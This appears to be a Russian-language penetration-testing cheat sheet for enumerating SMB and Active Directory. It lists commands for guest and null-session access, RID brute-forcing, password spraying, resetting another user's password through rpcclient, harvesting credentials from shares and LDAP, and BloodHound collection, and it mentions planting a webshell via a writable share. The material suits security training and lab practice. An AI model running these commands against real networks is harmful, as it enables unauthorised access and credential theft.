[← назад](README.md)

# SMB / AD Enumeration

## NetExec (nxc, бывший CrackMapExec)

Анонимный / гостевой доступ:
```bash
nxc smb <target> -u '' -p '' --shares
nxc smb <target> -u 'guest' -p '' --shares
nxc smb <target> -u 'Guest' -p '' --shares
```

RID bruteforce (перечисление пользователей через SID):
```bash
nxc smb <target> -u 'guest' -p '' --rid-brute
nxc smb <target> -u '' -p '' --rid-brute
```

Password spraying / проверка найденных кредов по списку юзеров:
```bash
nxc smb <target> -u users.txt -p pass.txt --continue-on-success
nxc smb <target> -u users_domain.txt -p '<password>' --continue-on-success
```

Проверка валидных кредов + шары:
```bash
nxc smb <target> -u '<user>' -p '<password>' --shares
```

## enum4linux
```bash
enum4linux -a <target>
```
`-a` — «всё сразу»: юзеры, шары, политика паролей, группы, ОС-инфо, RID
cycling. Хороший первый проход перед точечными `nxc`/`rpcclient`/
`ldapsearch`, особенно когда `nxc` не установлен.

## smbmap — энум прав на шарах (read/write по каждой папке)
```bash
smbmap -H <target> -r Users
smbmap -H <target> -u guest -p '' -r Users --depth 10
```
В отличие от `smbclient -L` (только список шар), `smbmap` сразу
показывает READ/WRITE-права текущего юзера на каждой шаре/подпапке —
удобно найти, куда можно писать (webshell через шару, перехватываемую
веб-сервером, или просто читать чужие файлы). `--depth` — глубина
рекурсии при обходе структуры папок.

## smbclient
```bash
smbclient -N -L <target>                      # список шар, null session
smbclient -U guest //<target>/<share>
smbclient -N //<target>/<share>
smbclient -U <user> //<target>/<share>
# внутри сессии:
#   ls
#   get <file>
#   put <file>
```

## RPC
```bash
# анонимная/null-сессия — часто достаточно для энумерации юзеров
rpcclient -U "" -N <target>
rpcclient $> enumdomusers

rpcclient -U "<DOMAIN>/<user>%<password>" <target>
# внутри:
#   setuserinfo2 <target_user> 23 "<new_password>"
```
`-U "" -N` — пустой юзер, без запроса пароля (null session). Если
`enumdomusers` отрабатывает анонимно — у вас уже есть список доменных
юзеров без единого креда.

## LDAP
```bash
# базовый энум с привязанной BASE DN
ldapsearch -x -H ldap://<target> -b "dc=<domain>,dc=<tld>" > ldapsearch.txt
grep 'description' ldapsearch.txt      # часто там пароли/подсказки

# анонимный запрос rootDSE (-s base) — узнать naming context/версию ПО,
# даже когда обычный bind запрещён
ldapsearch -h <target> -x -s base

# список всех юзеров объекта (anonymous bind, без указания BASE DN вручную)
ldapsearch -h <target> -x -b "DC=<domain>,DC=<tld>" -s sub "(&(objectclass=user))" \
  | grep sAMAccountName: | cut -f2 -d" "

# найти конкретный атрибут политики паролей (например историю паролей)
ldapsearch -h <target> -x -b "DC=<domain>,DC=<tld>" -s sub "*" \
  | grep -m 1 -B 10 pwdHistoryLength
```

## BloodHound (сбор данных для графа атак AD)
```bash
bloodhound-ce-python --zip -c All -d <domain> -u '<user>' -p'<password>' \
  -dc <DC-hostname> -ns <target-ip>
```

## Практический воркфлоу, который использовался
1. Анонимный/гостевой SMB → список шар → скачать всё читаемое
   (`prod.dtsConfig`, `IT-Onboarding-Checklist.txt`, `ResetPassword.vbs`,
   скрипты из `NETLOGON` и т.п. — там часто лежат креды открытым текстом).
2. `--rid-brute` под гостем → список доменных юзеров → в
   `users_domain.txt` (очистка вывода, см. ниже).
3. Полученные юзернеймы → AS-REP Roast / Kerberoast (см.
   [Active Directory → Kerberos](../04-active-directory/kerberos-attacks.md)).

Очистка вывода `--rid-brute` в список юзернеймов:
```bash
cat users.txt | grep 'SidTypeUser' | sed -E 's/.*\\//; s/ .*//' > users_domain.txt
```
